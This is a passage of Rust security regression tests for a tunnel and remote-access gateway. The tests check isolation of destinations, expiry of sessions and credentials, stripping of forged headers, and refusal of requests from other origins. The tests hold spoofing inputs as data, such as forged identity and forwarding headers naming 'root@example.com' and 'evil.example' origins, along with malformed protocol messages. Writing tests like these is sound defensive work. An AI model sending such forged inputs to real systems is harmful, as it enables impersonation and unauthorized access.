    let mut t = entry::ws(env, "/terminal/box/ws", &[("cookie", &cast.carol.cookie), ("origin", &origin), ("x-forwarded-for", "10.9.8.7")]).await.expect("the terminal");
    entry::log_in(&mut t, entry::hello(&w.me)).await.expect("Carol logs in");
    let (out, err, ok) = w.carol_ssh.ssh(&["box", "echo gw"]).await;
    assert!(ok && out == "gw\n", "the control: an ssh from 127.0.0.1 needs no header: {err}");
    env.eventually("the audit log", Duration::from_secs(10), || async {
        let log = audit(env, &cast.admin).await;
        ["tunnel.connect", "ssh.terminal", "ssh.connect"].iter().all(|a| log.iter().any(|e| e["action"] == *a))
    })
    .await;
    for e in audit(env, &cast.admin).await.iter().filter(|e| ["tunnel.connect", "ssh.terminal", "ssh.connect"].contains(&e["action"].as_str().unwrap_or_default())) {
        let detail = e["detail"].as_str().unwrap_or_default();
        if detail.contains("10.9.8.7") || !detail.contains("127.0.0.1") {
            wrong.push(format!("{}: {detail}", e["action"]));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// L22, ISO-R6, ISO-A1. The browser's RDP client says where it wants to go (RDCleanPath's
/// `destination`), and the server ignores it: a desktop goes to its own tunnel only, whether the
/// page names another listener on this machine, another tunnel or the management host. Messages
/// that aren't RDCleanPath (truncated, a length beyond the message, a megabyte of nothing) close
/// that desktop and nothing else. The controls: each request reached `pc`'s machine, and a desktop
/// still opens afterwards.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_desktop_goes_to_its_own_machine_whatever_the_page_asks() {
    use futures_util::SinkExt;
    use tokio_tungstenite::tungstenite::Message;
    let Some(w) = w4(None, "", "", "").await else { return };
    let (env, cast) = (&w.env, &w.cast);
    let bystander = entry::CountingTcp::start().await;
    let request: [u8; 19] = [3, 0, 0, 19, 14, 0xe0, 0, 0, 0, 0, 0, 1, 0, 8, 0, 3, 0, 0, 0];
    let mut wrong = Vec::new();
    let destinations = [format!("127.0.0.1:{}", bystander.port), format!("db.{BASE}:22"), format!("localhost:{}", env.mgmt_port), "box".into()];
    for (i, destination) in destinations.iter().enumerate() {
        let mut ws = entry::ws_as(env, "/desktop/pc/ws", &cast.carol.cookie).await.expect("the desktop opens");
        let pdu = ironrdp_rdcleanpath::RDCleanPathPdu::new_request(request.to_vec(), destination.clone(), "token".into(), None).unwrap();
        ws.send(Message::binary(pdu.to_der().unwrap())).await.unwrap();
        env.eventually("the request reaches pc", Duration::from_secs(20), || async { w.every.opened("pc") > i }).await;
    }
    if bystander.accepted() > 0 || w.every.opened("db") > 0 || w.every.opened("box") > 0 {
        wrong.push(format!("a destination the page named was reached: bystander {}, db {}, box {}", bystander.accepted(), w.every.opened("db"), w.every.opened("box")));
    }
    let valid = ironrdp_rdcleanpath::RDCleanPathPdu::new_request(request.to_vec(), "pc".into(), "token".into(), None).unwrap().to_der().unwrap();
    for junk in [valid[..valid.len() / 2].to_vec(), vec![0x30, 0x84, 0x7f, 0xff, 0xff, 0xff, 0x02, 0x01], vec![0u8; 1024 * 1024]] {
        let mut ws = entry::ws_as(env, "/desktop/pc/ws", &cast.carol.cookie).await.expect("the desktop opens");
        let _ = ws.send(Message::binary(junk)).await;
        if !entry::ws_ends(&mut ws, false).await {
            wrong.push("a message that isn't RDCleanPath left the desktop open".into());
        }
    }
    let mut d = entry::ws_as(env, "/desktop/pi/ws", &cast.carol.cookie).await.expect("the control: a desktop opens afterwards");
    assert!(entry::desktop_echo(&mut d, b"", b"RFB 003.008\n").await.is_some());
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// L19, L20, ISO-I6. What a credential opens ends with it: a browser terminal and a desktop opened
/// with a management session, and a `magicpipes up` connection opened with a pass approved in
/// that browser (which lasts as long as a session), close once the session and the pass expire
/// (`session_max_age_secs` = 20 here), as the session's next request is refused. The controls: all
/// three work while the session does, and the session is then refused.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_open_terminal_desktop_or_connection_ends_with_the_credential_that_opened_it() {
    let top = "trusted_proxies = [\"127.0.0.1/32\"]\n[users]\nsession_max_age_secs = 20";
    let Some(w) = w4(Some(top), "", "", "").await else { return };
    let env = &w.env;
    // A fresh session, with its whole life ahead of it.
    let session = common::cast::sign_in_again(env, &w.cast.carol.email).await;
    let mut t = entry::ws_as(env, "/terminal/box/ws", &session).await.expect("the terminal");
    entry::log_in(&mut t, entry::hello(&w.me)).await.expect("the control: Carol logs in");
    let mut d = entry::ws_as(env, "/desktop/pi/ws", &session).await.expect("the desktop");
    assert!(entry::desktop_echo(&mut d, b"", b"RFB 003.008\n").await.is_some(), "the control");
    // `magicpipes up` on any computer, approved in Carol's browser.
    let ca = env.ca_path.to_string_lossy().to_string();
    let mut child = env.cli_spawn(&["up", "db", "--no-admin", "--no-browser", "--json", "--server", &env.server_url(), "--ca-cert", &ca]);
    let link = {
        use tokio::io::AsyncBufReadExt;
        let mut lines = tokio::io::BufReader::new(child.stderr.take().unwrap()).lines();
        let link = tokio::time::timeout(Duration::from_secs(30), async {
            while let Ok(Some(line)) = lines.next_line().await {
                if let Some(at) = line.find("/cli?code=") {
                    return line[at..].trim().to_string();
                }
            }
            panic!("no approval link");
        })
        .await
        .unwrap();
        // Read the rest of its stderr until it ends: the prompt goes out in several writes, and a
        // write to a closed pipe makes `eprintln!` panic, which would end `up` here.
        tokio::spawn(async move { while let Ok(Some(_)) = lines.next_line().await {} });
        link
    };
    let approval = env.ui(&link, Some(&session), None).await;
    let code = link.split("code=").nth(1).unwrap().to_string();
    let done = env.ui("/cli", Some(&session), Some(&[("csrf", &approval.csrf()), ("code", &code), ("answer", "approve")])).await;
    assert!(done.html.contains("carries on by itself"), "the control: approved: {}", done.html);
    let local = {
        use tokio::io::AsyncBufReadExt;
        let mut line = String::new();
        let mut out = tokio::io::BufReader::new(child.stdout.as_mut().unwrap());
        tokio::time::timeout(Duration::from_secs(60), out.read_line(&mut line)).await.expect("up says where its apps are").unwrap();
        let v: Value = serde_json::from_str(&line).unwrap_or_else(|_| panic!("{line:?}"));
        let db = v["apps"].as_array().and_then(|a| a.iter().find(|a| a["name"] == "db")).unwrap_or_else(|| panic!("{v}"));
        format!("{}:{}", db["address"].as_str().unwrap(), db["port"]).parse::<std::net::SocketAddr>().unwrap()
    };
    let mut c = tokio::net::TcpStream::connect(local).await.unwrap();
    assert!(entry::echoes(&mut c).await, "the control: up db");
    env.eventually("the session to expire", Duration::from_secs(60), || async { env.ui("/account", Some(&session), None).await.status != StatusCode::OK }).await;
    let mut wrong = Vec::new();
    if !entry::ends(&mut c).await {
        wrong.push("the up connection outlived the pass that opened it");
    }
    if !entry::ws_ends(&mut t, true).await {
        wrong.push("the terminal outlived the session that opened it");
    }
    if !entry::ws_ends(&mut d, false).await {
        wrong.push("the desktop outlived the session that opened it");
    }
    let _ = env.cli(&["down"]).await;
    drop(child);
    let _ = env.cli(&["agent", "stop"]).await;
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-032's 6a (the owner's choice after the audit), ISO-I6. A connect pass traded for an API
/// token lasts 8 hours, so a script's connection is no longer cut after 5 to 15 minutes; and it
/// never outlasts its token: a token with 8 seconds left gives a pass that ends with it, the
/// connection that pass opened ends then, and the pass opens nothing afterwards. The controls:
/// both connections echo first, and the long pass's connection still echoes once the short one's
/// has ended.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_connection_opened_with_an_api_token_has_eight_hours_and_never_longer_than_the_token() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let echo = common::tcp_echo_app().await;
    cast.add(&env, &cast.laptop_a, &[&echo.port.to_string(), "--tcp", "--name", "db", "--tag", TEAM_A]).await;
    let bearer = |pass: &str| format!("Bearer {pass}");

    let now = magicpipes_core::unix_now();
    let (s, v) = env.api_json("POST", "/api/v1/passes", Some(&cast.alice.api), json!({})).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let lasts = v["expires_at"].as_i64().unwrap() - now;
    assert!((8 * 3600 - 5..=8 * 3600 + 5).contains(&lasts), "a pass for an API token lasts 8 hours, not {lasts} s");
    let mut long = entry::connect(&env, "db", &[("authorization", &bearer(v["pass"].as_str().unwrap()))]).await.expect("connect db");
    assert!(entry::echoes(&mut long).await, "the control: connect db with the 8-hour pass");

    let brief = api_token(&env, &cast.alice.cookie, "ends soon").await;
    expires_in(&env, &brief, 8);
    let now = magicpipes_core::unix_now();
    let (s, v) = env.api_json("POST", "/api/v1/passes", Some(&brief), json!({})).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let lasts = v["expires_at"].as_i64().unwrap() - now;
    assert!((1..=8).contains(&lasts), "a pass ends no later than its token: {lasts} s");
    let pass = bearer(v["pass"].as_str().unwrap());
    let mut short = entry::connect(&env, "db", &[("authorization", &pass)]).await.expect("connect db");
    assert!(entry::echoes(&mut short).await, "the control: connect db with the pass of a token about to expire");

    assert!(entry::ends(&mut short).await, "a connection outlived the API token whose pass opened it");
    // The connection ends in the pass's last second, so the pass may open one more for the rest of it.
    let refused = || async { entry::connect(&env, "db", &[("authorization", &pass)]).await.err().map(|e| e.0) == Some(401) };
    env.eventually("the pass to be refused once its token expired", Duration::from_secs(5), refused).await;
    assert_eq!(env.api_json("POST", "/api/v1/passes", Some(&brief), json!({})).await.0, StatusCode::UNAUTHORIZED, "the expired token");
    assert!(entry::echoes(&mut long).await, "the 8-hour pass's connection ended with the other");
}

// ---- T04: the open findings from T03 --------------------------------------------------------------

/// SEC-027, ISO-R5, ISO-B5, S8, P10, L11. What Carol was given for a name's earlier tunnel is no use
/// on the next tunnel that holds the name, even one she may use: Alice's private `app` (team:a)
/// goes, Bob's private `app` (team:b, which Carol also holds) takes the name. Her tunnel cookie
/// from Alice's `app` doesn't open Bob's, and a sign-in code issued for Alice's `app`, redeemed after
/// the change (within its 60 s), gives no cookie; both would skip what a new sign-in does (SEC-012's
/// measures). Nothing reaches Bob's app as Carol until she signs in to it. The controls: the cookie
/// worked on Alice's `app`, and a sign-in of her own to Bob's lets her in.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_cookie_or_code_from_a_names_earlier_tunnel_is_no_use_on_the_next() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let (alice_app, bob_app) = (EvilApp::start(labelled("alice")).await, EvilApp::start(labelled("bob")).await);
    let app = hostname(cast.add(&env, &cast.laptop_a, &[&alice_app.port.to_string(), "--name", "app", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let cookie = tunnel_cookie(&env, &app, &cast.carol.cookie).await.unwrap();
    assert_eq!(env.tunnel_get(&app, "/whoami", &cookie, false).await.body, format!("alice path=/whoami user={}", cast.carol.email), "the control");
    // A sign-in to Alice's app, as far as the code: the browser holds it, not yet redeemed.
    let first = env.tunnel_get(&app, "/", "", true).await;
    let state = first.cookie_prefixed("__Host-mp_state_").expect("state cookie");
    let mgmt = format!("https://{}:{}", env.mgmt_host, env.mgmt_port);
    let at = first.location.unwrap().strip_prefix(&mgmt).expect("to the management host").to_string();
    let auth = env.ui(&at, Some(&cast.carol.cookie), None).await;
    let (_, fragment) = auth.location.as_deref().and_then(|l| l.split_once('#')).expect("a code").to_owned();
    let fragment = fragment.to_string();

    assert!(cast.cli(&env, &cast.laptop_a, &["remove", "app"]).await.status.success());
    release_name(&env, &cast.admin, "app").await;
    let bobs = cast.add(&env, &cast.laptop_b, &[&bob_app.port.to_string(), "--name", "app", "--tag", TEAM_B]).await;
    assert_eq!(hostname(bobs["public_url"].as_str().unwrap()), app);
    let mut wrong = Vec::new();
    let r = env.tunnel_get(&app, "/whoami", &cookie, false).await;
    if r.status.is_success() {
        wrong.push(format!("Carol's cookie from Alice's app opened Bob's: {} {}", r.status, r.body));
    }
    let done = env.tunnel_post(&app, "/.magicpipes/callback", &state, &fragment).await;
    if let Some(c) = done.cookie("__Host-mp_tunnel").filter(|c| c.len() > "__Host-mp_tunnel=".len()) {
        let r = env.tunnel_get(&app, "/whoami", &c, false).await;
        wrong.push(format!("a code issued for Alice's app gave a cookie for Bob's ({} {})", r.status, r.body));
    }
    let before = bob_app.seen().len();
    let as_carol = bob_app.seen().iter().filter(|s| s.all("x-magicpipes-user").contains(&cast.carol.email.as_str())).count();
    if as_carol > 0 {
        wrong.push(format!("Bob's app got {as_carol} request(s) as Carol before she signed in to it"));
    }
    // The control: her own sign-in to Bob's app.
    let fresh = tunnel_cookie(&env, &app, &cast.carol.cookie).await.unwrap();
    assert_eq!(env.tunnel_get(&app, "/whoami", &fresh, false).await.body, format!("bob path=/whoami user={}", cast.carol.email), "the control");
    assert_eq!(bob_app.seen().len(), before + 1);
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-028, ISO-I4. A header name that differs from one the server strips or sets only by `_` for
/// `-` is read as that header by application servers that map both to one variable
/// (`HTTP_X_FORWARDED_PREFIX`). None reaches an application from a client: `X_Forwarded_Prefix`,
/// `X_Forwarded_For`, `X_Forwarded_Host`, `X_Forwarded_Proto`, `X_Real_IP`, `X_Original_URL`,
/// `X_MagicPipes_User` and `X_MagicPipes_User_Id`, on a request, a readiness probe and an upgrade,
/// to a public and a private tunnel. The control: `X-Theirs` arrives everywhere.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn underscore_spellings_of_forwarding_and_identity_headers_never_reach_an_application() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(with_upgrades("site")).await;
    let site = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await["public_url"].as_str().unwrap());
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let carol = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await.unwrap();
    let forged = [
        ("X_Forwarded_Prefix", "/evil"),
        ("X_Forwarded_For", "203.0.113.66"),
        ("X_Forwarded_Host", "evil.example"),
        ("X_Forwarded_Proto", "http"),
        ("X_Real_IP", "203.0.113.66"),
        ("X_Original_URL", "/admin"),
        ("X_MagicPipes_User", "root@example.com"),
        ("X_MagicPipes_User_Id", "us_root"),
    ];
    let lines: String = forged.iter().map(|(k, v)| format!("{k}: {v}\r\n")).chain(["X-Theirs: 1\r\n".to_string()]).collect();
    let p = env.https_port;
    for (host, cookie) in [(&site, String::new()), (&wiki, carol)] {
        let cookie_line = if cookie.is_empty() { String::new() } else { format!("Cookie: {cookie}\r\n") };
        raw(&env, host, p, format!("GET /pooled HTTP/1.1\r\nHost: {host}:{p}\r\n{cookie_line}{lines}Connection: close\r\n\r\n").as_bytes()).await;
        raw(&env, host, p, format!("GET /probe HTTP/1.1\r\nHost: {host}:{p}\r\n{cookie_line}{lines}x-magicpipes-probe: nonce123\r\nConnection: close\r\n\r\n").as_bytes()).await;
        let (_ws, head) = raw_head(&env, host, p, upgrade_request(host, p, "/ws", &cookie, &lines).as_bytes()).await;
        assert!(head.starts_with("HTTP/1.1 101"), "{host}: {head}");
    }
    let seen: Vec<Seen> = app.seen().into_iter().filter(|s| s.path != "/").collect();
    assert_eq!(seen.len(), 6, "{:?}", app.paths());
    let mut wrong = Vec::new();
    for s in &seen {
        let host = s.all("host").first().copied().unwrap_or_default().to_string();
        assert_eq!(s.all("x-theirs"), ["1"], "the control: {host}{}", s.path);
        for (k, v) in forged {
            if s.all(k).contains(&v) {
                wrong.push(format!("{host}{}: {k}: {v} reached the app", s.path));
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-030, ISO-I6, Z7. Removing a sign-in provider ends what it alone vouched for: Mallory signed
/// in through it (linked by her address) and its tag rule gave her `team:b`; once Root removes the
/// provider on the Settings page, the session it gave her no longer works, nor the tunnel cookie
/// for Bob's `ci` she got with it, and the rule's tag no longer opens `ci` to her password session.
/// The controls: all three worked before.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn removing_a_provider_ends_what_it_alone_vouched_for() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let idp = common::FakeOidc::start().await;
    let app = CountingApp::start("bob-ci").await;
    let ci = hostname(cast.add(&env, &cast.laptop_b, &[&app.port.to_string(), "--name", "ci", "--tag", TEAM_B]).await["public_url"].as_str().unwrap());
    add_provider(&env, &cast.root.cookie, &idp, "idp", &["link_by_email"]).await;
    let rule = json!({ "source": idp.issuer, "claim": "groups", "value": "eng", "tag": TEAM_B });
    let (s, v) = env.api_json("POST", "/api/v1/tag-rules", Some(&cast.admin), rule).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let mut mallory = common::OidcPerson::new("mallory-sub", &cast.mallory.email);
    mallory.claims = json!({ "groups": ["eng"] });
    *idp.person.lock().unwrap() = mallory;
    let r = oidc_sign_in(&env, "idp").await;
    let session = r.cookie.clone().unwrap_or_else(|| panic!("Mallory signs in through the provider: {} {}", r.status, r.html));
    let cookie = tunnel_cookie(&env, &ci, &session).await.unwrap_or_else(|r| panic!("the control: the rule's tag opens ci: {}", r.html));
    assert_eq!(env.ui("/account", Some(&session), None).await.status, StatusCode::OK, "the control");
    assert!(tunnel_cookie(&env, &ci, &cast.mallory.cookie).await.is_ok(), "the control: the tag is her account's");

    let page = env.ui("/settings/providers/idp", Some(&cast.root.cookie), None).await;
    let gone = env.ui("/settings/providers/idp/delete", Some(&cast.root.cookie), Some(&[("csrf", &page.csrf())])).await;
    assert!(gone.status.is_redirection(), "{} {}", gone.status, gone.html);
    assert!(audit(&env, &cast.admin).await.iter().any(|e| e["action"] == "settings.oidc.delete"), "the provider is gone");
    let mut wrong = Vec::new();
    if env.ui("/account", Some(&session), None).await.status == StatusCode::OK {
        wrong.push("the session the provider gave still works".to_string());
    }
    let r = env.tunnel_get(&ci, "/", &cookie, false).await;
    if r.status.is_success() {
        wrong.push(format!("the tunnel cookie from that session still opens ci: {}", r.status));
    }
    if tunnel_cookie(&env, &ci, &cast.mallory.cookie).await.is_ok() {
        wrong.push("the tag the provider's rule gave still opens ci to her password session".to_string());
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-026, `CLAUDE.md` ("after any change to users ... call `ControlPlane::refresh`"). An address
/// confirmed with the emailed link counts at once: Dana's `dana@example.org`, once she follows the
/// link, gets `team:b` from an email-domain rule and opens Bob's `ci` straight away. The control:
/// after an unrelated change, which reloads the directory, the rule's tag is there.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_address_confirmed_by_its_emailed_link_gets_its_domain_tag_at_once() {
    let smtp = common::FakeSmtp::start().await;
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", &smtp.config()).await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("bob-ci").await;
    let ci = hostname(cast.add(&env, &cast.laptop_b, &[&app.port.to_string(), "--name", "ci", "--tag", TEAM_B]).await["public_url"].as_str().unwrap());
    let (s, v) = env.api_json("POST", "/api/v1/tag-rules", Some(&cast.admin), json!({ "source": "*", "claim": "", "value": "example.org", "tag": TEAM_B })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    member(&env, &cast.admin, "dana@example.org", &[], true).await;
    let dana = common::cast::sign_in_again(&env, "dana@example.org").await;
    assert!(tunnel_cookie(&env, &ci, &dana).await.is_err(), "the control: an unconfirmed address gets nothing");
    let sent = env.ui("/account/address", Some(&dana), Some(&[("csrf", &csrf(&env, &dana).await)])).await;
    assert!(sent.status.is_redirection(), "{} {}", sent.status, sent.html);
    let code = smtp.wait_for("dana@example.org", 1).await.code();
    let form = env.ui("/account/address/confirm", Some(&dana), None).await;
    let done = env.ui("/account/address/confirm", Some(&dana), Some(&[("csrf", &form.csrf()), ("code", &code)])).await;
    assert!(done.location.as_deref().is_some_and(|l| l.contains("done=")), "confirmed: {} {:?} {}", done.status, done.location, done.html);
    let at_once = tunnel_cookie(&env, &ci, &dana).await.is_ok();
    env.api_json("POST", "/api/v1/tags", Some(&cast.admin), json!({ "name": "unrelated" })).await;
    assert!(tunnel_cookie(&env, &ci, &dana).await.is_ok(), "the control: the email-domain rule gives team:b to a confirmed address");
    assert!(at_once, "the address counted only after an unrelated change reloaded the directory");
}

/// SEC-009 (the SSH gateway's half), ISO-I7. An intruder who held Carol's API token for a while
/// added an SSH key of their own. After an administrator resets her password (the way an account is
/// taken back), the key no longer opens the gateway as Carol, and the session it had open ends.
/// The controls: the key opened `box` as Carol before. Needs the owner's decision (SEC-009, "What
/// it should do"); this is the strict reading.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
#[ignore = "SEC-009: the strict reading, which the owner did not choose (decision 7): a reset keeps SSH keys and lists them; see an_ssh_key_listed_after_a_password_reset_ends_when_an_administrator_deletes_it"]
async fn a_password_reset_ends_an_ssh_key_an_intruder_added() {
    let Some(w) = w4(None, "", "", "").await else { return };
    let (env, cast) = (&w.env, &w.cast);
    let intruder = w.sshd.person("intruder", w.gateway, true).await;
    let (s, v) = env.api_json("POST", "/api/v1/ssh-keys", Some(&cast.carol.api), json!({ "name": "laptop", "public_key": intruder.public })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let mut held = ssh_held(&intruder, "box").await.expect("the control: the intruder's key opens box as Carol");
    let (s, _) = env.api("POST", &format!("/api/v1/users/{}/password", cast.carol.id), Some(&cast.admin)).await;
    assert_eq!(s, StatusCode::OK);
    let mut wrong = Vec::new();
    if !ssh_ends(&mut held).await {
        wrong.push("the intruder's open session outlived the reset".to_string());
    }
    let (_, err, ok) = intruder.ssh(&["box", "true"]).await;
    if ok {
        wrong.push(format!("the intruder's key still opens box as Carol after the reset {err}"));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// SEC-009 as the owner decided it (the SSH gateway's half; ledger, decision 7). A reset keeps
/// Carol's SSH keys and names each to the administrator with when it was added. The key an
/// intruder added through her API token is in that list; once the administrator deletes it there,
/// the session it had open ends and the key no longer opens the gateway as Carol. The control: it
/// opened `box` as Carol before. (`a_password_reset_ends_an_ssh_key_an_intruder_added` asserts the
/// stricter reading, which was not chosen.)
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_ssh_key_listed_after_a_password_reset_ends_when_an_administrator_deletes_it() {
    let Some(w) = w4(None, "", "", "").await else { return };
    let (env, cast) = (&w.env, &w.cast);
    let intruder = w.sshd.person("intruder", w.gateway, true).await;
    let (s, v) = env.api_json("POST", "/api/v1/ssh-keys", Some(&cast.carol.api), json!({ "name": "laptop", "public_key": intruder.public })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let mut held = ssh_held(&intruder, "box").await.expect("the control: the intruder's key opens box as Carol");
    let (s, reset) = env.api("POST", &format!("/api/v1/users/{}/password", cast.carol.id), Some(&cast.admin)).await;
    assert_eq!(s, StatusCode::OK);
    let listed = reset["ssh_keys"].as_array().and_then(|k| k.iter().find(|k| k["name"] == "laptop").cloned());
    let listed = listed.unwrap_or_else(|| panic!("the reset's answer doesn't list the SSH key the intruder added: {reset}"));
    assert!(listed["created_at"].as_str().is_some_and(|at| !at.is_empty()), "the key is listed without when it was added: {listed}");
    let (s, v) = env.api("DELETE", &format!("/api/v1/users/{}/ssh-keys/{}", cast.carol.id, listed["id"].as_str().unwrap()), Some(&cast.admin)).await;
    assert_eq!(s, StatusCode::NO_CONTENT, "{v}");
    let mut wrong = Vec::new();
    if !ssh_ends(&mut held).await {
        wrong.push("the intruder's open session outlived the key the administrator deleted".to_string());
    }
    let (_, err, ok) = intruder.ssh(&["box", "true"]).await;
    if ok {
        wrong.push(format!("the deleted key still opens box as Carol {err}"));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

// ---- T04: browsers without Fetch Metadata (LR-19) -------------------------------------------------

/// LR-19, ISO-B2, V4 (4.4, WebSockets). Without Fetch Metadata (Safari before 16.4), the browser
/// terminal and desktop WebSockets still refuse a page that isn't on the management host: they go
/// by `Origin`, which every browser sends with a WebSocket. A sibling tunnel's origin, `null` (a
/// sandboxed frame) and no `Origin` at all get 403, with Carol's session cookie, and nothing reaches
/// a machine. The control: the management host's own origin opens both.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn without_fetch_metadata_terminals_and_desktops_still_refuse_other_origins() {
    let Some(w) = w4(None, "", "", "").await else { return };
    let (env, cast) = (&w.env, &w.cast);
    let sibling = format!("https://web.{BASE}:{}", env.https_port);
    let lookalike = format!("https://{}.{BASE}:{}", env.mgmt_host, env.mgmt_port);
    let mut wrong = Vec::new();
    for path in ["/terminal/box/ws", "/desktop/pi/ws"] {
        for origin in [Some(sibling.as_str()), Some("null"), Some(lookalike.as_str()), None] {
            let mut headers = vec![("cookie", cast.carol.cookie.as_str())];
            if let Some(o) = origin {
                headers.push(("origin", o));
            }
            match entry::ws(env, path, &headers).await {
                Err(StatusCode::FORBIDDEN) => {}
                other => wrong.push(format!("{path} with Origin {origin:?}: {:?}", other.map(|_| "opened"))),
            }
        }
    }
    for name in ["box", "pi"] {
        if w.every.opened(name) > 0 {
            wrong.push(format!("{name}'s machine was reached"));
        }
    }
    assert!(entry::ws_as(env, "/terminal/box/ws", &cast.carol.cookie).await.is_ok(), "the control: the terminal");
    assert!(entry::ws_as(env, "/desktop/pi/ws", &cast.carol.cookie).await.is_ok(), "the control: the desktop");
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

/// LR-19, SEC-021's edge, ISO-B3. In a browser without Fetch Metadata, a sibling tunnel's form that
/// posts to `/.magicpipes/logout` sends `Origin: https://<sibling>` and no `Sec-Fetch-*`: the server
/// takes it for a client that isn't a browser and signs Carol out. `Origin` says where it came
/// from, so it shouldn't. The controls: her own page's POST (its own `Origin`, no `Sec-Fetch-*`), and
/// a client that sends neither header, sign out.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn without_fetch_metadata_a_siblings_post_does_not_sign_a_visitor_out() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = EvilApp::start(labelled("wiki")).await;
    let wiki = hostname(cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await["public_url"].as_str().unwrap());
    let carol = tunnel_cookie(&env, &wiki, &cast.carol.cookie).await.unwrap();
    let p = env.https_port;
    let logout = |headers: String| {
        let (env, wiki, carol) = (&env, wiki.clone(), carol.clone());
        let request = format!("POST /.magicpipes/logout HTTP/1.1\r\nHost: {wiki}:{p}\r\nCookie: {carol}\r\n{headers}Content-Length: 0\r\nConnection: close\r\n\r\n");
        async move {
            let text = raw(env, &wiki, p, request.as_bytes()).await;
            header_values(&text, "set-cookie").iter().any(|c| c.starts_with("__Host-mp_tunnel=;") && c.contains("Max-Age=0"))
        }
    };
    assert!(logout(format!("Origin: https://{wiki}:{p}\r\n")).await, "the control: her own page's POST signs out");
    assert!(logout(String::new()).await, "the control: a client that isn't a browser signs out");
    let mut wrong = Vec::new();
    for origin in [format!("https://evil.{BASE}"), format!("https://evil.{BASE}:{p}"), "https://evil.example".to_string()] {
        if logout(format!("Origin: {origin}\r\nContent-Type: application/x-www-form-urlencoded\r\n")).await {
            wrong.push(format!("a form from {origin} signed Carol out"));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

// ---- T05: the agent and its machine (W5) ---------------------------------------------------------

/// A new, empty directory of a test's own.
fn scratch(what: &str) -> std::path::PathBuf {
    static N: AtomicU32 = AtomicU32::new(0);
    let n = N.fetch_add(1, Ordering::Relaxed);
    let dir = std::env::temp_dir().join(format!("mp{}{}{n}", &what[..1], std::process::id() % 100_000));
    // Left by an earlier run that had this process id.
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::canonicalize(dir).unwrap()
}

/// A real agent of a [`hostile::HostileServer`], serving `db` (TCP) and `dns` (UDP) as its user
/// added them, and `gone`, added and then removed. `db` goes to `target`; `bystander` listens on
/// loopback too, and no tunnel names it.
struct Hostile {
    server: hostile::HostileServer,
    target: entry::CountingTcp,
    bystander: entry::CountingTcp,
    _dns: common::App,
    ids: std::collections::BTreeMap<&'static str, String>,
    dir: std::path::PathBuf,
}

async fn hostile_server(remote_upgrade: bool, exe: Option<&std::path::Path>, vars: &[(&str, &str)]) -> Hostile {
    let dir = scratch("hostile");
    let server = hostile::HostileServer::start(&dir, remote_upgrade).await;
    let (target, bystander, dns) = (entry::CountingTcp::start().await, entry::CountingTcp::start().await, common::udp_echo_app().await);
    let exe = exe.map_or_else(|| common::bin("magicpipes"), std::path::Path::to_path_buf);
    let mut ids = std::collections::BTreeMap::new();
    for (name, port, kind) in [("db", target.port, "--tcp"), ("dns", dns.port, "--udp"), ("gone", target.port, "--tcp")] {
        let out = server.cli_with(&exe, vars, &["add", &port.to_string(), kind, "--allow-any", "--name", name, "--json"]).await;
        let v: Value = serde_json::from_slice(&out.stdout).unwrap_or(Value::Null);
        assert!(out.status.success(), "add {name}: {v} {}\n{}", String::from_utf8_lossy(&out.stderr), server.agent_log());
        ids.insert(name, v["id"].as_str().unwrap_or_else(|| panic!("{v}")).to_string());
    }
    assert!(server.cli_with(&exe, vars, &["remove", "gone"]).await.status.success());
    Hostile { server, target, bystander, _dns: dns, ids, dir }
}

/// The status byte the agent answers a stream for tunnel `id` with.
async fn reach(s: &hostile::HostileServer, id: &str) -> Option<u8> {
    s.open_json(&json!({ "kind": "data", "tunnel_id": id })).await.1
}

/// The byte a [`magicpipes_core::proto::StreamStatus`] is sent as.
fn status_byte(s: magicpipes_core::proto::StreamStatus) -> Option<u8> {
    Some(s.byte())
}

/// ISO-R4, ISO-A1, S6. A hostile server reaches only what the agent's user configured: a stream
/// it opens names a tunnel id, and the agent maps it to its own table or refuses it. Unknown ids,
